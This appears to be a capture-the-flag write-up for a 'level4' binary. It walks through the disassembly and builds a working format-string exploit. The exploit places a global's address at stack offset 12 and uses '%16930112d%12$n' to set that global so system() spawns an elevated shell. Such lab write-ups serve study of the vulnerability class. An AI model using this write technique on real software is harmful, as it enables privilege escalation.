# Assembly Analysis for level4

## 1. `main` Function — Calls `n`

```assembly
0x080484a7 <+0>:    push   ebp
0x080484a8 <+1>:    mov    ebp,esp
0x080484aa <+3>:    and    esp,0xfffffff0
0x080484ad <+6>:    call   0x8048457 <n>
0x080484b2 <+11>:   leave
0x080484b3 <+12>:   ret
```

- `main` does nothing except call a function named `n`.
- The actual logic (and the vulnerability) lives inside `n`.

## 2. `n` Function — `fgets()`, a Call to `p`, and a Guarded `system()`

```assembly
0x08048457 <+0>:    push   ebp
0x08048458 <+1>:    mov    ebp,esp
0x0804845a <+3>:    sub    esp,0x218
0x08048460 <+9>:    mov    eax,ds:0x8049804
0x08048465 <+14>:   mov    DWORD PTR [esp+0x8],eax
0x08048469 <+18>:   mov    DWORD PTR [esp+0x4],0x200
0x08048471 <+26>:   lea    eax,[ebp-0x208]
0x08048477 <+32>:   mov    DWORD PTR [esp],eax
0x0804847a <+35>:   call   0x8048350 <fgets@plt>
0x0804847f <+40>:   lea    eax,[ebp-0x208]
0x08048485 <+46>:   mov    DWORD PTR [esp],eax
0x08048488 <+49>:   call   0x8048444 <p>
0x0804848d <+54>:   mov    eax,ds:0x8049810
0x08048492 <+59>:   cmp    eax,0x1025544
0x08048497 <+64>:   jne    0x80484a5 <n+78>
0x08048499 <+66>:   mov    DWORD PTR [esp],0x8048590
0x080484a0 <+73>:   call   0x8048360 <system@plt>
0x080484a5 <+78>:   leave
0x080484a6 <+79>:   ret
```

- `fgets()` reads up to `0x200` (512) bytes into a local buffer —
  length-checked, so a classic buffer overflow is not the intended path.
- The buffer is then passed as the sole argument to a function `p`.
- After `p` returns, a global variable at `0x8049810` is compared to
  `0x1025544` (**16930116** in decimal). If equal, `system()` is called.
- **Goal:** make this global variable equal `16930116` using only the
  format-string input, so `system()` executes.

## 3. `p` Function — Unsafe `printf()` Call

```assembly
0x08048444 <+0>:    push   ebp
0x08048445 <+1>:    mov    ebp,esp
0x08048447 <+3>:    sub    esp,0x18
0x0804844a <+6>:    mov    eax,DWORD PTR [ebp+0x8]
0x0804844d <+9>:    mov    DWORD PTR [esp],eax
0x08048450 <+12>:   call   0x8048340 <printf@plt>
0x08048455 <+17>:   leave
0x08048456 <+18>:   ret
```

- `p` receives the user's input (its one argument) and passes it straight to
  `printf()` with no format string of its own:
  ```c
  printf(buf);
  ```
- This is the same class of vulnerability as `level3`: a **format string
  vulnerability**, allowing arbitrary reads and writes via specifiers typed
  into the input itself.

## 4. Locating the Input Buffer's Position on the Stack

```text
$ python -c 'print "BBBB"+" %x"*15' | ./level4
BBBB b7ff26b0 bffff694 b7fd0ff4 0 0 bffff658 804848d
bffff450 200 b7fd1ac0 b7ff37d0 42424242 20782520 25207825 78252078
```

- `"BBBB"` (`0x42424242`) appears at the **12th** `%x` position, meaning the
  format string's own input buffer occupies argument position 12 — a
  different offset than `level3`, since the surrounding stack layout differs.

## 5. Placing the Target Address

```text
$ python -c 'print "\x10\x98\x04\x08"+"%12$x"' | ./level4
8049810
```

- `\x10\x98\x04\x08` is the address of the global variable (`0x08049810`) in
  little-endian.
- `%12$x` reads back argument 12 directly, confirming the address lands
  exactly where expected.

## 6. The Problem: Writing a Very Large Value

- The target value, `16930116`, is far larger than any reasonable amount of
  literal padding.
- A naive approach — padding with `16930112` (`16930116` minus the 4 address
  bytes already printed) literal bytes before `%12$n` — is technically
  correct but impractical: generating and sending ~16.9 million bytes of
  input is far too slow and memory-heavy to be usable.

```text
$ python -c 'print "\x10\x98\x04\x08"+"B"*16930112+"%12$n"' | ./level4
(does not complete in a reasonable time)
```

## 7. The Width-Specifier Trick

- `printf()` format specifiers support a **minimum field width**, e.g.
  `%5d` pads a number out to at least 5 characters.
- Setting an enormous width, `%16930112d`, makes `printf()` count as if it
  had output that many characters — without the exploit needing to actually
  supply that many bytes. The value being formatted can be anything small
  (e.g. `0`); only the padding width matters for the byte count.
- This turns a "write 16930116 bytes" problem into a few extra characters in
  the format string itself.

## 8. Building the Exploit Payload

```text
$ python -c 'print "\x10\x98\x04\x08"+"%16930112d%12$n"' | ./level4
```

- `\x10\x98\x04\x08` — address of the global variable (4 bytes).
- `%16930112d` — inflates the running output count: `4` (address bytes
  already printed) + `16930112` (width padding) = `16930116` total.
- `%12$n` — writes that running output count (`16930116` = `0x1025544`)
  into the address supplied as argument 12 (the global variable's address
  placed at the start of the input).

## 9. Execution

- With the global variable now equal to `0x1025544`, the comparison in `n`
  succeeds, and `system()` is called, spawning a shell with elevated
  (`level5`) privileges.

## Conclusion

`level4` has the same root cause as `level3` — `printf()` called directly on
user input — but requires writing a much larger numeric value into a global
variable via `%n`. Padding the output with literal bytes to reach that value
is impractical, so the exploit instead uses a `printf()` width specifier
(`%16930112d`) to inflate the output byte count cheaply, then writes that
count to the target address with a positional `%12$n`.

**Exploit:**
```bash
python -c 'print "\x10\x98\x04\x08"+"%16930112d%12$n"' | ./level4
```
